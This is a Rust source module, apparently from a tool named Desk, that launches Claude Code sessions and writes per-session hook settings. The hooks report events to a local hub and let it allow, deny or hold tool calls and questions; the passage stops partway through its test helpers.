//! Claude Code: the real interactive `claude` TUI, with per-spawn hooks that
//! report its state to the hub. Nothing is written to the user's settings.
//!
//! Verified on CLI 2.1.310 in a PTY: `http` hooks fire for every event except
//! SessionStart, so SessionStart is a `command` hook posting the same JSON.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use eyre::Result;
use serde::Deserialize;
use serde_json::{json, Value};
use uuid::Uuid;

use crate::asking::{Call, Denied};
use crate::background::{Reported, TaskKind};
use crate::pty::Spawn;

/// What to run: a new conversation with an id Desk chose, or one to resume.
pub enum Launch<'a> {
    New { session_id: &'a str },
    Resume { session_id: &'a str },
}

pub struct ClaudeSpawn<'a> {
    pub program: &'a Path,
    pub cwd: &'a Path,
    pub name: &'a str,
    pub launch: Launch<'a>,
    pub prompt: Option<&'a str>,
    /// Its files, written ([`SessionFiles::write`]).
    pub files: &'a SessionFiles,
    /// Its hook URL, for a plugin that doesn't read [`HOOK_FILE`]
    /// ([`plugin_reads_file`]); none for one that does.
    pub usage_url: Option<&'a str>,
    pub env: &'a BTreeMap<String, String>,
    /// The permission mode to start in ([`crate::mode`]); none, its own.
    pub mode: Option<crate::mode::Mode>,
    /// The model it runs (`--model`); none, Claude Code's own default. Only
    /// a name [`crate::plan::model_ok`] passes reaches its command line.
    pub model: Option<&'a str>,
    /// A boss served from a grant runs it: its pre-tool hook fails closed
    /// ([`hook_settings_for`]).
    pub fail_closed: bool,
}

const TOOL_EVENTS: [&str; 5] = [
    "PreToolUse",
    "PermissionRequest",
    "PostToolUse",
    // A tool that failed ends too. A question or plan turned down in its
    // dialog fires none (it ends in the permission phase): `idle_prompt`
    // says so.
    "PostToolUseFailure",
    // Auto mode refused a tool: the turn may end stuck on it.
    "PermissionDenied",
];
const PLAIN_EVENTS: [&str; 7] = [
    "UserPromptSubmit",
    "Notification",
    "Stop",
    // A turn an API error ended (its plan's limit, a refused sign-in): it
    // fires instead of Stop, verified on 2.1.319 ([`crate::limit`]).
    "StopFailure",
    "SubagentStart",
    "SubagentStop",
    "SessionEnd",
];

/// The question tool whose start Desk may hold for its boss to answer.
pub const DIALOG_TOOL: &str = "AskUserQuestion";

/// The plan a session presents to leave plan mode, whose start Desk may
/// hold for its boss to review.
pub const PLAN_TOOL: &str = "ExitPlanMode";

/// The tools whose start has its own hook entry, waiting for its boss.
const DIALOG_TOOLS: &str = "(AskUserQuestion|ExitPlanMode)";

/// How long its start's hook may take: past it, Claude Code goes on and its
/// dialog opens. Desk answers well within it ([`DIALOG_HOLD`]).
pub const DIALOG_WAIT_SECS: u64 = 60;

/// How long Desk holds a question's start for its boss to answer.
pub const DIALOG_HOLD: std::time::Duration = std::time::Duration::from_secs(45);

/// What approves a plan its boss reviewed, at its permission check: the
/// dialog that asks the person to approve it doesn't open. The documented
/// `PermissionRequest` allow; that the plan's check comes as one is not
/// yet seen on a real session (if it doesn't, the dialog opens as before).
pub fn plan_approved() -> Value {
    allow()
}

/// What answers a question at its start, so its dialog never opens: the
/// call is refused with the answer as its reason, which the model reads as
/// the person's (verified on Claude Code 2.1.325: it went on with it).
pub fn answered_for(message: &str) -> Value {
    json!({ "hookSpecificOutput": { "hookEventName": "PreToolUse",
        "permissionDecision": "deny", "permissionDecisionReason": message } })
}

/// How long a tool call's hook waits for Desk. Past it Claude Code goes on
/// as if Desk had said nothing, so what Desk refuses is refused within it.
pub(crate) const CALL_WAIT_SECS: u64 = 10;

fn http_hook(url: &str, timeout_secs: u64) -> Value {
    json!({ "type": "http", "url": url, "timeout": timeout_secs })
}

/// How long a permission request's hook keeps trying to reach a hub that
/// is restarting (an install, a crash) before Claude Code's own dialog
/// asks it instead.
pub const REACH_FOR_SECS: u64 = 60;

/// A permission request's hook: posted to Desk, and posted again while Desk
/// can't be reached (refused, reset, an empty reply, its hook file gone
/// until Desk writes it again) or answers with a
/// server error, every 3 s for up to [`REACH_FOR_SECS`], so a hub restart
/// never leaves the request to Claude Code's own dialog, where no answer
/// from Desk reaches it. Any other answer stands as it is (a 404: no such
/// session, Claude Code's dialog asks). A request Desk had held a while
/// when it went is reached for afresh. Never posted again once answered.
pub fn reaching_hook(hook_file: &Path, timeout_secs: u64) -> Result<Value> {
    let post = post_command(hook_file, "-s", timeout_secs)?;
    let tries = REACH_FOR_SECS / 3;
    Ok(json!({
        "type": "command",
        "command": format!(
            "b=$(cat); n=0; while :; do t0=$(date +%s); \
             o=$(printf '%s' \"$b\" | {post} -w '\\n%{{http_code}}'); r=$?; \
             c=$(printf '%s' \"$o\" | tail -n 1); o=$(printf '%s' \"$o\" | sed '$d'); \
             if [ $r -eq 0 ]; then case $c in 2??) printf '%s' \"$o\"; exit 0;; 5??) ;; *) exit 0;; esac; \
             else case $r in 2|7|26|52|55|56) ;; *) exit 0;; esac; fi; \
             [ $(( $(date +%s) - t0 )) -lt 10 ] || n=0; \
             n=$((n+1)); [ $n -le {tries} ] || exit 0; sleep 3; done"
        ),
        "timeout": timeout_secs + REACH_FOR_SECS + 10,
    }))
}

/// The `curl` a command hook posts its stdin with: where to is read from
/// `hook_file` ([`crate::devin::curl_config`]), so the command says only the
/// file. `-q` first: curl reads no `~/.curlrc` of the person's.
fn post_command(hook_file: &Path, flags: &str, max_secs: u64) -> Result<String> {
    let quote = |s: &str| {
        shlex::try_quote(s)
            .map(|q| q.into_owned())
            .map_err(|_| eyre::eyre!("a hook Desk couldn't quote"))
    };
    Ok(format!(
        "{} -q {flags} --max-time {max_secs} -K {} --data-binary @-",
        quote(crate::devin::curl_program())?,
        quote(&hook_file.display().to_string())?,
    ))
}

/// What a session that refuses a tool call Desk couldn't check is told.
pub const UNREACHED: &str = "Desk could not be reached to check this tool call, so it was refused.";

/// The hooks a session runs with; with `fail_closed`, its pre-tool hook is
/// a command that refuses the call (exit 2, Claude Code's blocking error)
/// whenever Desk doesn't answer it: a session a boss on another hub runs
/// never goes on unchecked because the hub was down or slow. An HTTP hook
/// that fails lets the call go on. An HTTP hook names `hook_url` itself;
/// a command reads it from `hook_file`.
pub fn hook_settings_for(
    hook_url: &str,
    hook_file: &Path,
    approval_timeout_secs: u64,
    fail_closed: bool,
) -> Result<Value> {
    let mut hooks = serde_json::Map::new();
    let post = post_command(hook_file, "-s", 5)?;
    hooks.insert(
        "SessionStart".into(),
        json!([{ "hooks": [{ "type": "command", "command": post, "timeout": 10 }] }]),
    );
    for event in TOOL_EVENTS {
        let timeout = if event == "PermissionRequest" {
            approval_timeout_secs
        } else {
            CALL_WAIT_SECS
        };
        let hook = match (fail_closed, event) {
            (true, "PreToolUse") => json!({
                "type": "command",
                "command": format!(
                    "{} || {{ echo '{UNREACHED}' >&2; exit 2; }}",
                    post_command(hook_file, "-sf", timeout)?
                ),
                "timeout": timeout + 5,
            }),
            (_, "PermissionRequest") => reaching_hook(hook_file, timeout)?,
            _ => http_hook(hook_url, timeout),
        };
        // A question's start has its own entry, waiting long enough for its
        // boss to answer it; every other call's, the catch-all (a matcher
        // is a regular expression: verified on 2.1.325 that it leaves the
        // question out). A dialog's start is never fail-closed: it allows
        // nothing (a question's answer, a plan's approval, goes through its
        // own permission check, which keeps the fail-closed hook).
        if event == "PreToolUse" {
            hooks.insert(
                event.into(),
                json!([
                    { "matcher": format!("^(?!{DIALOG_TOOLS}$).*"), "hooks": [hook] },
                    { "matcher": format!("^{DIALOG_TOOLS}$"), "hooks": [http_hook(hook_url, DIALOG_WAIT_SECS)] }
                ]),
            );
            continue;
        }
        hooks.insert(event.into(), json!([{ "matcher": "*", "hooks": [hook] }]));
    }
    for event in PLAIN_EVENTS {
        hooks.insert(
            event.into(),
            json!([{ "hooks": [http_hook(hook_url, 10)] }]),
        );
    }
    // Before a compaction the hub reads what the session said, so nothing
    // is lost to the summary; it answers at once, and never holds it up.
    hooks.insert(
        "PreCompact".into(),
        json!([{ "hooks": [http_hook(hook_url, 5)] }]),
    );
    Ok(json!({ "hooks": hooks }))
}

/// What a session's settings file says, beside its hooks.
pub struct SessionSettings<'a> {
    pub hook_url: &'a str,
    pub approval_timeout_secs: u64,
    /// Its theme for this session only (`auto` when it may follow the
    /// terminal, [`crate::first_run::claude_follows_terminal`]); none keeps
    /// the person's.
    pub theme: Option<&'a str>,
    /// As [`ClaudeSpawn::fail_closed`].
    pub fail_closed: bool,
}

/// A session's files in the hub's private run folder: each only this user
/// can read, written when it starts, there while it runs, removed when it
/// ends. Their names are their own: [`crate::devin::sessions_with_files`]
/// never takes one for a Devin session's.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SessionFiles {
    /// What `--settings` names.
    pub settings: PathBuf,
    /// The curl config its command hooks post with, which Desk's plugin
    /// reads its address from too.
    pub hook: PathBuf,
}

const SETTINGS_SUFFIX: &str = ".claude-settings.json";
const HOOK_SUFFIX: &str = ".claude-hook";

impl SessionFiles {
    pub fn of(run_dir: &Path, id: Uuid) -> Self {
        let n = id.simple();
        Self {
            settings: run_dir.join(format!("{n}{SETTINGS_SUFFIX}")),
            hook: run_dir.join(format!("{n}{HOOK_SUFFIX}")),
        }
    }

    /// Writes them. `run_dir` is made the owner's alone first.
    pub fn write(&self, run_dir: &Path, s: &SessionSettings<'_>) -> Result<()> {
        let wrote = (|| -> Result<()> {
            self.write_hook(run_dir, s.hook_url)?;
            let settings = settings(&self.hook, s)?;
            crate::devin_config::write_private(&self.settings, settings.to_string().as_bytes())
        })();
        if wrote.is_err() {
            // Half a session's files are none.
            self.end();
        }
        wrote
    }

    fn write_hook(&self, run_dir: &Path, hook_url: &str) -> Result<()> {
        crate::token_pipe::private_run_dir(run_dir)?;
        crate::devin_config::write_private(
            &self.hook,
            crate::devin::curl_config(hook_url)?.as_bytes(),
        )
    }

    /// Whether the hook file says `hook_url`, as it was written.
    /// Only a plain file is read: anything else there could hold the reader up.
    pub fn hook_says(&self, hook_url: &str) -> bool {
        let plain = std::fs::symlink_metadata(&self.hook).is_ok_and(|m| m.is_file());
        plain
            && crate::devin::curl_config(hook_url)
                .is_ok_and(|said| std::fs::read_to_string(&self.hook).is_ok_and(|now| now == said))
    }

    /// Writes a running session's hook file again, at once (a hook reading
    /// it never finds half): the system clears old files out of its temp
    /// folder, and without it no command hook would reach Desk.
    pub fn restore_hook(&self, run_dir: &Path, hook_url: &str) -> Result<()> {
        crate::token_pipe::private_run_dir(run_dir)?;
        let new = self.new_hook();
        // Made afresh, never opened as whatever is there.
        let _ = std::fs::remove_file(&new);
        let config = crate::devin::curl_config(hook_url)?;
        crate::devin_config::write_private_with(&new, config.as_bytes(), true)?;
        Ok(std::fs::rename(&new, &self.hook)?)
    }

    /// Where its hook file is written before it takes its place.
    fn new_hook(&self) -> PathBuf {
        self.hook.with_extension("claude-hook-new")
    }

    pub fn end(&self) {
        for f in [&self.settings, &self.hook, &self.new_hook()] {
            match std::fs::remove_file(f) {
                Ok(()) => {}
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
                Err(e) => {
                    tracing::warn!(file = %f.display(), error = %e, "couldn't remove a Claude Code session's file")
                }
            }
        }
    }
}

/// The Claude Code sessions whose files are in `run_dir`: at the hub's
/// start, those no longer running are ended ([`SessionFiles::end`]).
pub fn sessions_with_files(run_dir: &Path) -> Vec<Uuid> {
    let Ok(entries) = std::fs::read_dir(run_dir) else {
        return Vec::new();
    };
    let mut ids: Vec<Uuid> = entries
        .filter_map(|e| e.ok())
        .filter_map(|e| {
            let name = e.file_name().to_string_lossy().into_owned();
            let stem = name
                .strip_suffix(SETTINGS_SUFFIX)
                .or_else(|| name.strip_suffix(HOOK_SUFFIX))?;
            Uuid::try_parse(stem).ok()
        })
        .collect();
    ids.sort();
    ids.dedup();
    ids
}

/// Whether every one of Desk's plugins in `dirs` (`:`-separated) finds the
/// hub by [`HOOK_FILE`]: one that does ships `hooks/address.ts`. Desk and
/// the hub are updated apart, so an older plugin is still given
/// [`USAGE_URL`]. A folder that isn't Desk's plugin says nothing of it.
pub fn plugin_reads_file(dirs: Option<&str>) -> bool {
    dirs.into_iter()
        .flat_map(|d| d.split(':'))
        .map(|d| Path::new(d).join("hooks"))
        .filter(|h| h.join("desk-hook.sh").is_file())
        .all(|h| h.join("address.ts").is_file())
}

fn settings(hook_file: &Path, s: &SessionSettings<'_>) -> Result<Value> {
    let mut settings = hook_settings_for(
        s.hook_url,
        hook_file,
        s.approval_timeout_secs,
        s.fail_closed,
    )?;
    // Desk's own line tools are allowed up front: in auto mode Claude Code's
    // classifier would otherwise judge `reply` and the rest like any outside
    // call, and a refusal there becomes a card that waits on the person.
    // Only these: every other tool goes through Desk's hooks as before.
    settings["permissions"] = json!({ "allow": line_tools_allowed() });
    if let Some(theme) = s.theme {
        settings["theme"] = Value::String(theme.into());
    }
    Ok(settings)
}

pub fn spawn(s: &ClaudeSpawn<'_>) -> Spawn {
    let mut args = match s.launch {
        Launch::New { session_id } => vec!["--session-id".to_string(), session_id.to_string()],
        Launch::Resume { session_id } => vec!["--resume".to_string(), session_id.to_string()],
    };
    args.extend([
        "-n".to_string(),
        s.name.to_string(),
        "--settings".to_string(),
        s.files.settings.display().to_string(),
    ]);
    args.extend(s.mode.into_iter().flat_map(crate::mode::Mode::claude_args));
    // Its own argument, never an option: a name that could read as one
    // (`-…`, a space, a quote) is never passed. Desk refuses such a name
    // before it gets here ([`crate::engine::model_ok`]).
    if let Some(m) = s.model.filter(|m| crate::plan::model_ok(m)) {
        args.extend(["--model".to_string(), m.to_string()]);
    }
    // A session a boss served from a grant runs reads the person's own
    // settings and Desk's alone: none its repository brings (a pull or a
    // merge can add `.claude/settings.json`), which could switch hooks off
    // or allow what the boss may not.
    if s.fail_closed {
        args.extend(["--setting-sources".to_string(), "user".to_string()]);
    }
    // Its prompt is a prompt whatever it says: after `--`, nothing in it is
    // read as an option (`--settings …` would be).
    if let Some(p) = s.prompt {
        args.extend(["--".to_string(), p.to_string()]);
    }
    let mut env = s.env.clone();
    env.remove(USAGE_URL);
    if let Some(url) = s.usage_url {
        env.insert(USAGE_URL.into(), url.to_string());
    }
    env.insert(HOOK_FILE.into(), s.files.hook.display().to_string());
    Spawn {
        program: s.program.to_path_buf(),
        args,
        cwd: s.cwd.to_path_buf(),
        env,
    }
}

/// How Claude Code names Desk's plugin's line tools: `mcp__desk__reply`.
pub const LINE_TOOL_PREFIX: &str = "mcp__desk__";

/// What Claude Code names Desk's plugin's line tools (`mcp__desk__reply`),
/// as `permissions.allow` lists them.
pub fn line_tools_allowed() -> Vec<String> {
    crate::line::TOOLS
        .iter()
        .map(|t| format!("{LINE_TOOL_PREFIX}{}", t.name))
        .collect()
}

/// Whether the tool Claude Code calls `name` is one of Desk's own line
/// tools. What turns one down is the line's own rule, said to the session
/// in the call's result (Claude Code marks it as a permission rule's
/// refusal): never auto mode's, nor anything the person is to allow.
pub fn is_line_tool(name: &str) -> bool {
    name.starts_with(LINE_TOOL_PREFIX)
}

/// Where Desk's plugin posts the plan's rate limits from.
pub const USAGE_URL: &str = "DESK_USAGE_URL";

/// Names the file Desk's plugin reads its session's address from
/// ([`SessionFiles::hook`]).
pub const HOOK_FILE: &str = "DESK_HOOK_FILE";

#[derive(Debug, Deserialize)]
struct Payload {
    hook_event_name: String,
    session_id: Option<String>,
    transcript_path: Option<String>,
    source: Option<String>,
    prompt: Option<String>,
    tool_name: Option<String>,
    tool_input: Option<Value>,
    tool_use_id: Option<String>,
    is_interrupt: Option<bool>,
    notification_type: Option<String>,
    message: Option<String>,
    last_assistant_message: Option<String>,
    rate_limits: Option<Value>,
    agent_id: Option<String>,
    reason: Option<String>,
    background_tasks: Option<Vec<BackgroundTask>>,
    error: Option<String>,
    /// `StopFailure`'s, said in the hooks reference as text; read as any
    /// value, so a shape it changes to never loses the whole hook.
    error_details: Option<Value>,
    cwd: Option<String>,
}

/// One entry of a `Stop`'s `background_tasks`.
#[derive(Debug, Deserialize)]
struct BackgroundTask {
    id: String,
    #[serde(rename = "type")]
    kind: String,
    status: String,
    /// A sub-agent's: what it was given to do.
    description: Option<String>,
    /// A shell's: what it runs.
    command: Option<String>,
}

/// The prompts Claude Code submits itself when background work it started
/// ends: not the person's words.
pub(crate) const ENGINE_PROMPTS: [&str; 2] = ["<task-notification>", "<agent-message from="];

#[derive(Debug, Clone, PartialEq)]
pub enum Hook {
    SessionStart {
        session_id: Option<String>,
        transcript: Option<String>,
        resumed: bool,
    },
    Prompt(String),
    /// A message on Desk's line that Desk's plugin submitted: not the
    /// person's words. Its marker.
    Delivered {
        prompt: String,
        mark: String,
    },
    ToolStart {
        tool: String,
        call: Call,
        /// The call's id (`tool_use_id`), when the CLI says.
        id: Option<String>,
        /// Its input whole: what its permission request, which names no
        /// call, is matched to it by.
        input: Value,
    },
    /// A tool that waits on the person until they answer it in the
    /// terminal: a question it asks, its plan to approve. Its call's id,
    /// when the CLI says, is what its end is matched by.
    Question {
        id: Option<String>,
        question: Question,
        /// An `AskUserQuestion` at its start (`PreToolUse`): its whole
        /// input, every question and its options. Its boss may answer it
        /// there, before its dialog opens ([`answered_for`]).
        asks: Option<Value>,
        /// Its permission check (`PermissionRequest`), not its start.
        check: bool,
        /// The plan it presents in full (`ExitPlanMode`'s input), when sent:
        /// what a boss's approval is matched to.
        plan: Option<String>,
    },
    /// Auto mode refused a tool call: the call's id, when the CLI says.
    Denied {
        denied: Denied,
        id: Option<String>,
    },
    Permission {
        tool: String,
        detail: String,
        /// What it asks in full: what a boss's answer is judged by.
        request: crate::model::Request,
    },
    ToolEnd {
        id: Option<String>,
        /// Esc stopped it (`PostToolUseFailure` with `is_interrupt`).
        interrupt: bool,
        /// It failed (and not by Esc): the tool, and the error's first line,
        /// for Desk's breaker.
        failed: Option<String>,
    },
    /// Back at its prompt with nothing on screen (`idle_prompt`).
    AtPrompt,
    NeedsInput(String),
    /// What a dialog asked was answered (an MCP server's request for input).
    InputAnswered,
    Stop {
        transcript: Option<String>,
        reply: Option<String>,
        /// What it left running, when the CLI says.
        background: Option<Vec<Reported>>,
    },
    /// Its turn ended on an API error (`StopFailure`): the plan's limit,
    /// or another failure, as [`crate::limit::of_stop_failure`] reads it.
    StopFailure {
        transcript: Option<String>,
        /// What Claude Code said of it: "You've hit your 5-hour limit ·
        /// resets 9am".
        reply: Option<String>,
        failure: crate::limit::TurnFailure,
        /// What it left running, when the CLI says (2.1.319's doesn't).
        background: Option<Vec<Reported>>,
    },
    /// It was signed in again inside (`/login`, `auth_success`): it runs on
    /// the CLI's own sign-in from now on.
    SignedIn,
    /// Claude Code went on by itself: background work it started ended.
    Woken,
    SubagentStart(String),
    SubagentStop(String),
    SessionEnd,
    /// Claude Code is about to compact the conversation: its record is
    /// read now, ahead of everything else, so a flush never waits.
    PreCompact,
    /// Desk's plugin reporting the plan's rate limits (`DeskUsage`).
    Usage(Value),
    Other,
}

pub fn parse_hook(body: &[u8]) -> eyre::Result<Hook> {
    let p: Payload = serde_json::from_slice(body)?;
    let tool = || {
        tool_summary(
            p.tool_name.as_deref().unwrap_or("tool"),
            p.tool_input.as_ref(),
        )
    };
    let question = question_of(
        p.tool_name.as_deref().unwrap_or_default(),
        p.tool_input.as_ref(),
    );
    Ok(match p.hook_event_name.as_str() {
        "SessionStart" => Hook::SessionStart {
            session_id: p.session_id,
            transcript: p.transcript_path,
            resumed: p.source.as_deref() == Some("resume"),
        },
        "UserPromptSubmit" => match p.prompt.unwrap_or_default() {
            prompt
                if ENGINE_PROMPTS
                    .iter()
                    .any(|e| prompt.trim_start().starts_with(e)) =>
            {
                Hook::Woken
            }
            prompt => match crate::line::is_delivery(&prompt) {
                Some(mark) => Hook::Delivered { prompt, mark },
                None => Hook::Prompt(prompt),
            },
        },
        "PreToolUse" | "PermissionRequest" if question.is_some() => Hook::Question {
            id: p.tool_use_id.clone(),
            question: question.unwrap_or_default(),
            asks: (p.hook_event_name == "PreToolUse"
                && matches!(p.tool_name.as_deref(), Some(DIALOG_TOOL | PLAN_TOOL)))
            .then(|| p.tool_input.clone())
            .flatten(),
            check: p.hook_event_name == "PermissionRequest",
            plan: (p.tool_name.as_deref() == Some(PLAN_TOOL))
                .then(|| plan_of(p.tool_input.as_ref()))
                .flatten(),
        },
        "PreToolUse" => Hook::ToolStart {
            tool: tool().0,
            call: Call::of(
                p.tool_name.as_deref().unwrap_or("tool"),
                p.tool_input.as_ref(),
            ),
            id: p.tool_use_id.clone(),
            input: p.tool_input.clone().unwrap_or(Value::Null),
        },
        "PermissionDenied" => Hook::Denied {
            denied: Denied::from_hook(
                p.tool_name.as_deref().unwrap_or("tool"),
                p.tool_input.as_ref(),
                p.reason.as_deref().unwrap_or_default(),
            ),
            id: p.tool_use_id.clone(),
        },
        "PermissionRequest" => {
            let (tool, detail) = tool();
            Hook::Permission {
                tool,
                detail,
                request: crate::model::Request {
                    tool: p.tool_name.clone().unwrap_or_default(),
                    input: p.tool_input.clone().unwrap_or(Value::Null),
                    cwd: p.cwd.clone(),
                    // Claude Code's hook doesn't say whether a tool only reads.
                    read_only: false,
                },
            }
        }
        "PostToolUse" | "PostToolUseFailure" => Hook::ToolEnd {
            id: p.tool_use_id.clone(),
            interrupt: p.is_interrupt == Some(true),
            failed: (p.hook_event_name == "PostToolUseFailure" && p.is_interrupt != Some(true))
                .then(|| {
                    format!(
                        "{}: {}",
                        tool().0,
                        clip(p.error.as_deref().unwrap_or_default())
                    )
                }),
        },
        "Notification" => match p.notification_type.as_deref() {
            // An older CLI says no kind: a dialog, as it only notified then.
            None => Hook::NeedsInput(p.message.unwrap_or_default()),
            Some(kind) if WAITING_NOTICES.contains(&kind) => {
                Hook::NeedsInput(p.message.unwrap_or_default())
            }
            Some(kind) if ANSWERED_NOTICES.contains(&kind) => Hook::InputAnswered,
            Some("idle_prompt") => Hook::AtPrompt,
            // Signed in again inside it (`/login`): it runs on that sign-in.
            Some("auth_success") => Hook::SignedIn,
            // Idle at its prompt (the turn's end says that), signed in,
            // finished, and the like: nothing waits.
            Some(_) => Hook::Other,
        },
        "Stop" => Hook::Stop {
            transcript: p.transcript_path,
            reply: p.last_assistant_message.filter(|m| !m.trim().is_empty()),
            background: p.background_tasks.map(running_tasks),
        },
        "StopFailure" => {
            let details = p
                .error_details
                .as_ref()
                .and_then(Value::as_str)
                .map(str::to_string);
            let reply = p
                .last_assistant_message
                .filter(|m| !m.trim().is_empty())
                .or(details.filter(|m| !m.trim().is_empty()));
            Hook::StopFailure {
                transcript: p.transcript_path,
                failure: crate::limit::of_stop_failure(
                    p.error.as_deref().unwrap_or("unknown"),
                    reply.as_deref(),
                ),
                reply,
                background: p.background_tasks.map(running_tasks),
            }
        }
        "SubagentStart" => p.agent_id.map_or(Hook::Other, Hook::SubagentStart),
        "SubagentStop" => p.agent_id.map_or(Hook::Other, Hook::SubagentStop),
        "SessionEnd" => Hook::SessionEnd,
        "PreCompact" => Hook::PreCompact,
        "DeskUsage" => Hook::Usage(p.rate_limits.unwrap_or(Value::Null)),
        _ => Hook::Other,
    })
}

/// The tasks of a turn's end that still run.
fn running_tasks(tasks: Vec<BackgroundTask>) -> Vec<Reported> {
    tasks
        .into_iter()
        .filter(|t| t.status == "running")
        .map(|t| {
            let kind = match t.kind.as_str() {
                "shell" => TaskKind::Shell,
                _ => TaskKind::Agent,
            };
            Reported {
                id: t.id,
                kind,
                label: t.description.or(t.command),
            }
        })
        .collect()
}

/// The `Notification` kinds that mean a dialog waits on the person, as
/// Claude Code 2.1.317 names them. The rest (`idle_prompt`, `auth_success`,
/// `agent_completed`, `computer_use_enter`, `quota_auto_resume_fired`, …)
/// don't.
const WAITING_NOTICES: [&str; 4] = [
    "permission_prompt",
    "elicitation_dialog",
    "elicitation_url_dialog",
    "worker_permission_prompt",
];

/// The `Notification` kinds that say an MCP server's request was answered.
const ANSWERED_NOTICES: [&str; 2] = ["elicitation_response", "elicitation_complete"];

/// What a tool that waits on the person asks them: one of its own dialogs,
/// not a permission prompt.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Question {
    /// `Question` or `Plan`.
    pub tool: String,
    pub detail: String,
    pub why: Option<String>,
    pub options: Option<Vec<String>>,
}

const QUESTION_MAX: usize = 300;

/// The question a call of `tool` asks, when it is one that waits on the
/// person: `AskUserQuestion` (one dialog for all its questions, answered
/// one after another, the call ending once the last is), or `ExitPlanMode`
/// (its plan, to approve). Seen with AskUserQuestion on Claude Code
/// 2.1.317 in auto mode: `PreToolUse` when its dialog opens, and one
/// `PostToolUse` once its last question is answered. ExitPlanMode is taken
/// to do the same. Whether a `Notification` or `PermissionRequest` also
/// comes in between isn't recorded anywhere; either is the same question.
pub fn question_of(tool: &str, input: Option<&Value>) -> Option<Question> {
    match tool {
        "AskUserQuestion" => {
            let questions = input?.get("questions")?.as_array()?;
            let first = questions.first()?;
            let text = |v: &Value, k: &str| {
                v.get(k)
                    .and_then(Value::as_str)
                    .map(str::trim)
                    .filter(|t| !t.is_empty())
                    .map(str::to_string)
            };
            let detail = text(first, "question").or_else(|| text(first, "header"))?;
            let options: Vec<String> = first
                .get("options")
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
                .filter_map(|o| text(o, "label"))
                .collect();
            let mut why = Vec::new();
            if questions.len() > 1 {
                why.push(format!("1 of {} questions", questions.len()));
            }
            if first.get("multiSelect").and_then(Value::as_bool) == Some(true) {
                why.push("pick any".to_string());
            }
            Some(Question {
                tool: "Question".into(),
                detail: crate::crew::clip(&detail, QUESTION_MAX),
                why: (!why.is_empty()).then(|| format!("({})", why.join(", "))),
                options: (!options.is_empty()).then_some(options),
            })
        }
        "ExitPlanMode" => {
            let heading = input
                .and_then(|i| i.get("plan"))
                .and_then(Value::as_str)
                .and_then(|plan| {
                    plan.lines()
                        .map(|l| l.trim().trim_start_matches('#').trim())
                        .find(|l| !l.is_empty())
                })
                .map(clip)
                .unwrap_or_default();
            Some(Question {
                tool: "Plan".into(),
                detail: heading,
                why: None,
                options: None,
            })
        }
        _ => None,
    }
}

/// The plan an `ExitPlanMode` call presents, in full.
pub fn plan_of(input: Option<&Value>) -> Option<String> {
    input?.get("plan")?.as_str().map(str::to_string)
}

/// The sub-agent a hook fired inside, if it fired inside one.
pub fn agent_of(body: &[u8]) -> Option<String> {
    serde_json::from_slice::<Payload>(body).ok()?.agent_id
}

const DETAIL_MAX: usize = 160;

/// Its first line, to `DETAIL_MAX`, ending in `…` when anything was left
/// out: what follows a command's first line runs too, and the overseer's
/// read-only approvals take a clipped command as one they can't judge.
fn clip(s: &str) -> String {
    let mut lines = s.trim().lines();
    let line = lines.next().unwrap_or_default().trim();
    let more = lines.next().is_some();
    if !more && line.chars().count() <= DETAIL_MAX {
        line.to_string()
    } else {
        format!("{}…", line.chars().take(DETAIL_MAX).collect::<String>())
    }
}

/// A short label for the tool (`Bash`, `Edit`, `workforce · memory.recall`)
/// and the detail a person needs to approve it (the command, the file).
pub fn tool_summary(name: &str, input: Option<&Value>) -> (String, String) {
    let field = |k: &str| input.and_then(|i| i.get(k)).and_then(Value::as_str);
    let label = match name.strip_prefix("mcp__") {
        Some(rest) => rest.replacen("__", " · ", 1),
        None => name.to_string(),
    };
    let detail = field("command")
        .or_else(|| field("file_path"))
        .or_else(|| field("notebook_path"))
        .or_else(|| field("path"))
        .or_else(|| field("url"))
        .or_else(|| field("pattern"))
        .map(clip)
        .unwrap_or_default();
    let shown = if detail.is_empty() {
        label.clone()
    } else {
        format!("{label}({detail})")
    };
    (clip(&shown), detail)
}

pub fn allow() -> Value {
    json!({ "hookSpecificOutput": { "hookEventName": "PermissionRequest", "decision": { "behavior": "allow" } } })
}

pub fn deny() -> Value {
    deny_saying("Denied from Desk.")
}

/// A deny with why and what to do instead, which the session reads and
/// goes on from.
pub fn deny_saying(message: &str) -> Value {
    json!({ "hookSpecificOutput": { "hookEventName": "PermissionRequest",
        "decision": { "behavior": "deny", "message": message } } })
}

/// A tool call the person allowed for the session: it runs without a
/// prompt, and in auto mode without the classifier (verified on 2.1.314).
pub fn allow_call() -> Value {
    json!({ "hookSpecificOutput": { "hookEventName": "PreToolUse",
        "permissionDecision": "allow",
        "permissionDecisionReason": "Allowed for this session in Desk." } })
}

/// A tool call refused before it runs, with why: Claude reads the reason
/// and carries on without it (hooks reference, PreToolUse decision
/// control).
pub fn deny_call(reason: &str) -> Value {
    json!({ "hookSpecificOutput": { "hookEventName": "PreToolUse",
        "permissionDecision": "deny",
        "permissionDecisionReason": reason } })
}

/// A tool call asked before it runs, with why: Claude raises its own
/// permission request for it, which Desk is asked (hooks reference,
/// PreToolUse decision control, `ask`).
pub fn ask_call(reason: &str) -> Value {
    json!({ "hookSpecificOutput": { "hookEventName": "PreToolUse",
        "permissionDecision": "ask",
        "permissionDecisionReason": reason } })
}

/// Words Claude reads beside a tool call's result, in its running turn
/// (hooks reference, "Add context for Claude": `additionalContext` on
/// PreToolUse, deciding nothing, PostToolUse and PostToolUseFailure).
pub fn context(event: &str, text: &str) -> Value {
    json!({ "hookSpecificOutput": { "hookEventName": event, "additionalContext": text } })
}

/// No decision: Claude Code shows its own permission dialog in the terminal.
pub fn ask_in_terminal() -> Value {
    json!({})
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    const URL: &str = "http://127.0.0.1:9/hook/a/b";

    fn hook_settings(url: &str, approval_timeout_secs: u64) -> Value {
        settings_of(url, approval_timeout_secs, false)
    }

    fn settings_of(url: &str, approval_timeout_secs: u64, fail_closed: bool) -> Value {
        hook_settings_for(
            url,
            Path::new("/run/s.claude-hook"),
            approval_timeout_secs,
            fail_closed,
        )
        .unwrap()
    }

    /// A session's files in `dir`, posting to `url`.
    fn files_in(dir: &Path, url: &str, theme: Option<&str>, fail_closed: bool) -> SessionFiles {
        let run = dir.join("run");
        let files = SessionFiles::of(&run, Uuid::nil());
        let said = SessionSettings {
            hook_url: url,
